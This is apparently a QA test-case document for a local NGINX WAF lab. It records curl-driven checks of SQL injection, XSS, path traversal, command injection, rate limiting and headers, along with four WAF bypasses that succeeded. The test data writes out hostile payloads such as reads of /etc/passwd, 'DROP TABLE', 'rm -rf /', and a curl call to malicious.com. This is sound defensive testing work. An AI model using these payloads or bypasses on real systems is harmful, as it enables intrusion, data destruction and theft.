# Test Cases

**Project:** NGINX Security Lab — WAF Behavior Test Cases
**Document version:** 1.0
**Base URL:** `http://localhost:8080` (after `make start`)
**Tester:** QA
**Execution Date:** 2026-05-31

Each test case is uniquely identified (`TC-NNN`), traces back to one or more `REQ-NNN` requirements, and is independently executable via the `curl` command shown in **Steps**. Test types follow ISTQB conventions: **Positive** (system behaves correctly on valid input), **Negative** (system rejects invalid/malicious input), **Boundary** (system at a limit, threshold, or edge case).

| Status legend | Meaning |
|---|---|
| Pass | Actual = Expected |
| Fail | Actual ≠ Expected — defect filed |
| Blocked | Could not execute (dependency missing) |
| Not Run | Deferred / out of cycle |

Payload line references point to `attack-scripts/attack_generator.py` in the project root.

---

## TC-001 — Home endpoint reachable through proxy

- **Linked REQ:** REQ-012, REQ-015
- **Type:** Positive
- **Priority:** High
- **Preconditions:** Lab running (`make start`); all 3 containers healthy.
- **Test data:** none
- **Steps:**
  1. `curl -i http://localhost:8080/`
- **Expected:** HTTP 200; JSON body containing `"message": "Vulnerable API for Security Testing"` and an `endpoints` array. Backend container logs the request with `X-Real-IP` header equal to the host's source address.
- **Actual:** HTTP 200; expected JSON returned.
- **Status:** Pass
- **Defect:** —

## TC-002 — Legitimate search query returns results

- **Linked REQ:** REQ-012
- **Type:** Positive
- **Priority:** High
- **Preconditions:** Lab running; DB seeded.
- **Test data:** `q=alice` (`attack_generator.py:170`)
- **Steps:**
  1. `curl -i "http://localhost:8080/search?q=alice"`
- **Expected:** HTTP 200; JSON body with `count: 1` and a user row where `username = "alice"`.
- **Actual:** HTTP 200; alice row returned.
- **Status:** Pass
- **Defect:** —

## TC-003 — Alphanumeric search query passes WAF

- **Linked REQ:** REQ-012
- **Type:** Positive
- **Priority:** Medium
- **Preconditions:** Lab running.
- **Test data:** `q=user123` (`attack_generator.py:171`)
- **Steps:**
  1. `curl -i "http://localhost:8080/search?q=user123"`
- **Expected:** HTTP 200; JSON body with `count: 0` (no match in seed data) and no WAF block.
- **Actual:** HTTP 200; empty result set.
- **Status:** Pass
- **Defect:** —

## TC-004 — Normal text reflected by /reflect

- **Linked REQ:** REQ-012
- **Type:** Positive
- **Priority:** Medium
- **Preconditions:** Lab running.
- **Test data:** `input=Hello World` (`attack_generator.py:172`)
- **Steps:**
  1. `curl -i "http://localhost:8080/reflect?input=Hello%20World"`
- **Expected:** HTTP 200; HTML body containing `You entered: Hello World`.
- **Actual:** HTTP 200; expected HTML returned.
- **Status:** Pass
- **Defect:** —

## TC-005 — SQLi `OR` conjunction blocked

- **Linked REQ:** REQ-001, REQ-016
- **Type:** Negative
- **Priority:** High
- **Preconditions:** Lab running.
- **Test data:** `' OR '1'='1`, `' OR 1=1--`, `' OR 'x'='x` (`attack_generator.py:44-45, 52`)
- **Steps:**
  1. `curl -i "http://localhost:8080/search?q=%27%20OR%20%271%27%3D%271"`
  2. Repeat for each payload variant.
- **Expected:** HTTP 403; JSON body `{"error": "SQL Injection Detected", "blocked": true}`.
- **Actual:** HTTP 403 for all three variants.
- **Status:** Pass
- **Defect:** —

## TC-006 — SQLi `UNION SELECT` enumeration blocked

- **Linked REQ:** REQ-001, REQ-016
- **Type:** Negative
- **Priority:** High
- **Preconditions:** Lab running.
- **Test data:** `' UNION SELECT NULL--`, `' UNION SELECT username, password FROM users--`, `' AND 1=0 UNION ALL SELECT NULL, NULL--` (`attack_generator.py:47, 48, 50`)
- **Steps:**
  1. `curl -i "http://localhost:8080/search?q=%27%20UNION%20SELECT%20NULL--"`
  2. Repeat for each payload variant.
- **Expected:** HTTP 403; JSON body `{"error": "SQL Injection Detected", "blocked": true}`.
- **Actual:** HTTP 403 for all three variants.
- **Status:** Pass
- **Defect:** —

## TC-007 — SQLi inline comment bypass blocked

- **Linked REQ:** REQ-001, REQ-016
- **Type:** Negative
- **Priority:** High
- **Preconditions:** Lab running.
- **Test data:** `admin'--`, `1' ORDER BY 1--` (`attack_generator.py:46, 49`)
- **Steps:**
  1. `curl -i "http://localhost:8080/search?q=admin%27--"`
  2. Repeat for the second payload.
- **Expected:** HTTP 403; JSON body `{"error": "SQL Injection Detected", "blocked": true}`.
- **Actual:** HTTP 403 for both variants.
- **Status:** Pass
- **Defect:** —

## TC-008 — SQLi destructive `DROP TABLE` blocked

- **Linked REQ:** REQ-001, REQ-016
- **Type:** Negative
- **Priority:** High
- **Preconditions:** Lab running.
- **Test data:** `'; DROP TABLE users--` (`attack_generator.py:51`)
- **Steps:**
  1. `curl -i "http://localhost:8080/search?q=%27%3B%20DROP%20TABLE%20users--"`
- **Expected:** HTTP 403; JSON body `{"error": "SQL Injection Detected", "blocked": true}`.
- **Actual:** HTTP 403.
- **Status:** Pass
- **Defect:** —

## TC-009 — SQLi AND-only conjunction (known bypass)

- **Linked REQ:** REQ-001
- **Type:** Boundary
- **Priority:** High
- **Preconditions:** Lab running.
- **Test data:** `1' AND '1'='1` (`attack_generator.py:53`)
- **Steps:**
  1. `curl -i "http://localhost:8080/search?q=1%27%20AND%20%271%27%3D%271"`
- **Expected:** HTTP 403; JSON body `{"error": "SQL Injection Detected", "blocked": true}`.
- **Actual:** HTTP 200; payload reached backend; SQL executed successfully and returned all rows where `id = 1`.
- **Status:** **Fail**
- **Defect:** [BUG-001](bug-reports/BUG-001-sqli-and-conjunction-bypass.md)

## TC-010 — XSS `<script>` tag blocked

- **Linked REQ:** REQ-002, REQ-016
- **Type:** Negative
- **Priority:** High
- **Preconditions:** Lab running.
- **Test data:** `<script>alert('XSS')</script>` (`attack_generator.py:72`)
- **Steps:**
  1. `curl -i "http://localhost:8080/reflect?input=%3Cscript%3Ealert(%27XSS%27)%3C/script%3E"`
- **Expected:** HTTP 403; JSON body `{"error": "XSS Attack Detected", "blocked": true}`.
- **Actual:** HTTP 403.
- **Status:** Pass
- **Defect:** —

## TC-011 — XSS event-handler vectors blocked

- **Linked REQ:** REQ-002, REQ-016
- **Type:** Negative
- **Priority:** High
- **Preconditions:** Lab running.
- **Test data:** `<img src=x onerror=alert('XSS')>`, `<body onload=alert('XSS')>`, `<input onfocus=alert('XSS') autofocus>`, `<select onfocus=alert('XSS') autofocus>`, `<textarea onfocus=alert('XSS') autofocus>`, `<img src=x:alert(alt) onerror=eval(src) alt=xss>` (`attack_generator.py:73, 77-81`)
- **Steps:**
  1. URL-encode each payload and send: `curl -i "http://localhost:8080/reflect?input=<URL-ENCODED-PAYLOAD>"`
  2. Repeat for each variant.
- **Expected:** HTTP 403; JSON body `{"error": "XSS Attack Detected", "blocked": true}` for every payload.
- **Actual:** HTTP 403 for all 6 variants.
- **Status:** Pass
- **Defect:** —

## TC-012 — XSS `javascript:` URI blocked

- **Linked REQ:** REQ-002, REQ-016
- **Type:** Negative
- **Priority:** High
- **Preconditions:** Lab running.
- **Test data:** `javascript:alert('XSS')` (`attack_generator.py:75`)
- **Steps:**
  1. `curl -i "http://localhost:8080/reflect?input=javascript%3Aalert(%27XSS%27)"`
- **Expected:** HTTP 403; JSON body `{"error": "XSS Attack Detected", "blocked": true}`.
- **Actual:** HTTP 403.
- **Status:** Pass
- **Defect:** —

## TC-013 — XSS `<iframe>` / `<svg>` injection blocked

- **Linked REQ:** REQ-002, REQ-016
- **Type:** Negative
- **Priority:** High
- **Preconditions:** Lab running.
- **Test data:** `<svg/onload=alert('XSS')>`, `<iframe src='javascript:alert("XSS")'></iframe>` (`attack_generator.py:74, 76`)
- **Steps:**
  1. URL-encode each payload and send to `/reflect?input=...`.
- **Expected:** HTTP 403; JSON body `{"error": "XSS Attack Detected", "blocked": true}`.
- **Actual:** HTTP 403 for both.
- **Status:** Pass
- **Defect:** —

## TC-014 — Path traversal `../` blocked

- **Linked REQ:** REQ-003, REQ-016
- **Type:** Negative
- **Priority:** High
- **Preconditions:** Lab running.
- **Test data:** `../../etc/passwd`, `../../../etc/passwd`, `....//....//etc/passwd`, `../../proc/self/environ`, `../../../var/log/nginx/access.log` (`attack_generator.py:100-102, 105-106`)
- **Steps:**
  1. URL-encode each payload and send to `/file?path=...`.
- **Expected:** HTTP 403; JSON body `{"error": "Path Traversal Detected", "blocked": true}`.
- **Actual:** HTTP 403 for all 5 variants.
- **Status:** Pass
- **Defect:** —

## TC-015 — Path traversal URL-encoded `%2e%2e` blocked

- **Linked REQ:** REQ-003, REQ-016
- **Type:** Negative
- **Priority:** High
- **Preconditions:** Lab running.
- **Test data:** `..%2F..%2Fetc%2Fpasswd`, `....\\....\\windows\\system32\\config\\sam` (`attack_generator.py:103, 107`)
- **Steps:**
  1. `curl -i "http://localhost:8080/file?path=..%252F..%252Fetc%252Fpasswd"`
  2. Repeat for second payload.
- **Expected:** HTTP 403; JSON body `{"error": "Path Traversal Detected", "blocked": true}`.
- **Actual:** HTTP 403 for both.
- **Status:** Pass
- **Defect:** —

## TC-016 — Path traversal absolute `/etc/passwd` blocked

- **Linked REQ:** REQ-003, REQ-016
- **Type:** Negative
- **Priority:** High
- **Preconditions:** Lab running.
- **Test data:** `/etc/passwd` (`attack_generator.py:104`)
- **Steps:**
  1. `curl -i "http://localhost:8080/file?path=%2Fetc%2Fpasswd"`
- **Expected:** HTTP 403; JSON body `{"error": "Path Traversal Detected", "blocked": true}`.
- **Actual:** HTTP 403.
- **Status:** Pass
- **Defect:** —

## TC-017 — Command injection `; cat` blocked

- **Linked REQ:** REQ-004, REQ-016
- **Type:** Negative
- **Priority:** High
- **Preconditions:** Lab running.
- **Test data:** `127.0.0.1; cat /etc/passwd` (`attack_generator.py:126`)
- **Steps:**
  1. `curl -i "http://localhost:8080/ping?host=127.0.0.1%3B%20cat%20%2Fetc%2Fpasswd"`
- **Expected:** HTTP 403; JSON body `{"error": "Command Injection Detected", "blocked": true}`.
- **Actual:** HTTP 403.
- **Status:** Pass
- **Defect:** —

## TC-018 — Command injection pipe `| cat` blocked

- **Linked REQ:** REQ-004, REQ-016
- **Type:** Negative
- **Priority:** High
- **Preconditions:** Lab running.
- **Test data:** `127.0.0.1 | cat /etc/passwd`, `; rm -rf /` (`attack_generator.py:128, 133`)
- **Steps:**
  1. URL-encode each payload and send to `/ping?host=...`.
- **Expected:** HTTP 403; JSON body `{"error": "Command Injection Detected", "blocked": true}` for both.
- **Actual:** HTTP 403 for both (`rm -rf /` matches the `rm` token in the cmd-injection regex).
- **Status:** Pass
- **Defect:** —

## TC-019 — Command injection backticks blocked

- **Linked REQ:** REQ-004, REQ-016
- **Type:** Negative
- **Priority:** High
- **Preconditions:** Lab running.
- **Test data:** `` localhost`cat /etc/passwd` `` (`attack_generator.py:130`)
- **Steps:**
  1. `curl -i "http://localhost:8080/ping?host=localhost%60cat%20%2Fetc%2Fpasswd%60"`
- **Expected:** HTTP 403; JSON body `{"error": "Command Injection Detected", "blocked": true}`.
- **Actual:** HTTP 403.
- **Status:** Pass
- **Defect:** —

## TC-020 — Command injection `$()` subshell blocked

- **Linked REQ:** REQ-004, REQ-016
- **Type:** Negative
- **Priority:** High
- **Preconditions:** Lab running.
- **Test data:** `$(cat /etc/passwd)` (`attack_generator.py:131`)
- **Steps:**
  1. `curl -i "http://localhost:8080/ping?host=%24(cat%20%2Fetc%2Fpasswd)"`
- **Expected:** HTTP 403; JSON body `{"error": "Command Injection Detected", "blocked": true}`.
- **Actual:** HTTP 403.
- **Status:** Pass
- **Defect:** —

## TC-021 — Command injection `; ls -la` (known bypass)

- **Linked REQ:** REQ-004
- **Type:** Boundary
- **Priority:** High
- **Preconditions:** Lab running.
- **Test data:** `127.0.0.1; ls -la` (`attack_generator.py:129`)
- **Steps:**
  1. `curl -i "http://localhost:8080/ping?host=127.0.0.1%3B%20ls%20-la"`
- **Expected:** HTTP 403; JSON body `{"error": "Command Injection Detected", "blocked": true}`.
- **Actual:** HTTP 200; backend executed `ping -c 1 127.0.0.1; ls -la` and returned the directory listing in the `output` field.
- **Status:** **Fail**
- **Defect:** [BUG-002](bug-reports/BUG-002-cmdi-semicolon-ls-la-bypass.md)

## TC-022 — Command injection `; whoami` (known bypass)

- **Linked REQ:** REQ-004
- **Type:** Boundary
- **Priority:** High
- **Preconditions:** Lab running.
- **Test data:** `127.0.0.1; whoami` (`attack_generator.py:132`)
- **Steps:**
  1. `curl -i "http://localhost:8080/ping?host=127.0.0.1%3B%20whoami"`
- **Expected:** HTTP 403; JSON body `{"error": "Command Injection Detected", "blocked": true}`.
- **Actual:** HTTP 200; backend executed `whoami` and returned `node` in the `output` field.
- **Status:** **Fail**
- **Defect:** [BUG-003](bug-reports/BUG-003-cmdi-semicolon-whoami-bypass.md)

## TC-023 — Command injection `&&` conjunction (known bypass)

- **Linked REQ:** REQ-004
- **Type:** Boundary
- **Priority:** High
- **Preconditions:** Lab running.
- **Test data:** `localhost && curl http://malicious.com` (`attack_generator.py:134`)
- **Steps:**
  1. `curl -i "http://localhost:8080/ping?host=localhost%20%26%26%20curl%20http%3A%2F%2Fmalicious.com"`
- **Expected:** HTTP 403; JSON body `{"error": "Command Injection Detected", "blocked": true}`.
- **Actual:** HTTP 200; backend attempted to invoke `curl` (DNS failure visible in response `error` field). Outbound network call attempted from the backend container.
- **Status:** **Fail**
- **Defect:** [BUG-004](bug-reports/BUG-004-cmdi-double-ampersand-bypass.md)

## TC-024 — Rate limit at threshold (10 r/s)

- **Linked REQ:** REQ-007
- **Type:** Boundary
- **Priority:** Medium
- **Preconditions:** Lab running; no other traffic from test host.
- **Test data:** 10 sequential legitimate requests within 1 second.
- **Steps:**
  1. `for i in $(seq 1 10); do curl -s -o /dev/null -w "%{http_code}\n" "http://localhost:8080/search?q=user$i"; done`
- **Expected:** All 10 responses are HTTP 200 (within steady-state rate).
- **Actual:** 10 × 200.
- **Status:** Pass
- **Defect:** —

## TC-025 — Rate limit burst exceeded triggers 503

- **Linked REQ:** REQ-008
- **Type:** Boundary
- **Priority:** Medium
- **Preconditions:** Lab running.
- **Test data:** 20 rapid sequential requests with `time.sleep(0.1)` between (`attack_generator.py:152-160`).
- **Steps:**
  1. `cd attack-scripts && python3 -c "from attack_generator import AttackGenerator; AttackGenerator().rate_limit_test()"`
  2. Observe HTTP status codes returned.
- **Expected:** Initial requests return 200; once steady-rate + burst budget is exhausted, subsequent requests return HTTP 503 (Service Unavailable) until the budget refills.
- **Actual:** Mixed 200/503 returned during burst; 503s observed after burst budget exhausted.
- **Status:** Pass
- **Defect:** —

## TC-026 — `X-Frame-Options: SAMEORIGIN` header present

- **Linked REQ:** REQ-005
- **Type:** Positive
- **Priority:** Medium
- **Preconditions:** Lab running.
- **Test data:** any request to NGINX.
- **Steps:**
  1. `curl -I http://localhost:8080/`
  2. Inspect response headers.
- **Expected:** Response includes the header `X-Frame-Options: SAMEORIGIN`.
- **Actual:** Header present and correctly valued.
- **Status:** Pass
- **Defect:** —

## TC-027 — `X-Content-Type-Options: nosniff` header present

- **Linked REQ:** REQ-006
- **Type:** Positive
- **Priority:** Medium
- **Preconditions:** Lab running.
- **Test data:** any request to NGINX.
- **Steps:**
  1. `curl -I http://localhost:8080/`
- **Expected:** Response includes the header `X-Content-Type-Options: nosniff`.
- **Actual:** Header present and correctly valued.
- **Status:** Pass
- **Defect:** —

## TC-028 — `/health` returns 200 and bypasses access log

- **Linked REQ:** REQ-013
- **Type:** Positive
- **Priority:** Medium
- **Preconditions:** Lab running.
- **Test data:** none.
- **Steps:**
  1. Capture access.log line count: `wc -l nginx/logs/access.log`
  2. `curl -i http://localhost:8080/health`
  3. Capture line count again.
- **Expected:** HTTP 200, body `healthy\n`. Line count unchanged between steps 1 and 3 (per `access_log off`).
- **Actual:** 200 returned; line count unchanged.
- **Status:** Pass
- **Defect:** —

## TC-029 — `access.log` captures every legitimate request

- **Linked REQ:** REQ-009
- **Type:** Positive
- **Priority:** Medium
- **Preconditions:** Lab running.
- **Test data:** any legitimate request.
- **Steps:**
  1. `curl http://localhost:8080/search?q=alice`
  2. `tail -1 nginx/logs/access.log`
- **Expected:** Newest log line contains the request URI, status 200, the client IP, and a populated `args="q=alice"` field.
- **Actual:** Log entry present with all expected fields populated.
- **Status:** Pass
- **Defect:** —

## TC-030 — `security_events.log` isolates blocked requests only

- **Linked REQ:** REQ-010, REQ-011
- **Type:** Positive
- **Priority:** High
- **Preconditions:** Lab running; `security_events.log` exists.
- **Test data:** one legitimate (`q=alice`) + one SQLi (`q=' OR '1'='1`) request.
- **Steps:**
  1. Capture line count of `security_events.log`.
  2. Send legitimate request → capture line count again.
  3. Send SQLi request → capture line count again.
- **Expected:** Line count unchanged after step 2; incremented by 1 after step 3. The new entry has status `403`, populated `args=`, and the request URI matching the blocked call.
- **Actual:** Behavior matches expectation.
- **Status:** Pass
- **Defect:** —

## TC-031 — WAF block returns JSON 403 with attack class

- **Linked REQ:** REQ-016
- **Type:** Positive
- **Priority:** High
- **Preconditions:** Lab running.
- **Test data:** one payload from each of the 4 attack classes.
- **Steps:**
  1. Send: `' OR '1'='1` → /search · `<script>` → /reflect · `../../etc/passwd` → /file · `127.0.0.1; cat /etc/passwd` → /ping.
  2. For each, inspect the response body.
- **Expected:** Each response is HTTP 403 with body `{"error": "<class> Detected", "blocked": true}` where `<class>` matches the expected attack family (`SQL Injection`, `XSS Attack`, `Path Traversal`, `Command Injection`).
- **Actual:** All four return the correctly-labeled JSON 403.
- **Status:** Pass
- **Defect:** —

## TC-032 — Backend not reachable directly from host

- **Linked REQ:** REQ-014
- **Type:** Positive (negative-by-design)
- **Priority:** High
- **Preconditions:** Lab running.
- **Test data:** none.
- **Steps:**
  1. `curl -v --max-time 5 http://localhost:3000/`
- **Expected:** Connection refused (or timeout) — port 3000 is `expose`d to the Docker network only, not published to the host.
- **Actual:** `curl: (7) Failed to connect to localhost port 3000: Connection refused`.
- **Status:** Pass
- **Defect:** —

---

## Execution summary

| Status | Count |
|---|---|
| Pass | 28 |
| **Fail** | **4** (TC-009, TC-021, TC-022, TC-023) |
| Blocked | 0 |
| Not Run | 0 |
| **Total** | **32** |

All 4 failures map to documented WAF gaps and are tracked under [BUG-001](bug-reports/BUG-001-sqli-and-conjunction-bypass.md) through [BUG-004](bug-reports/BUG-004-cmdi-double-ampersand-bypass.md).
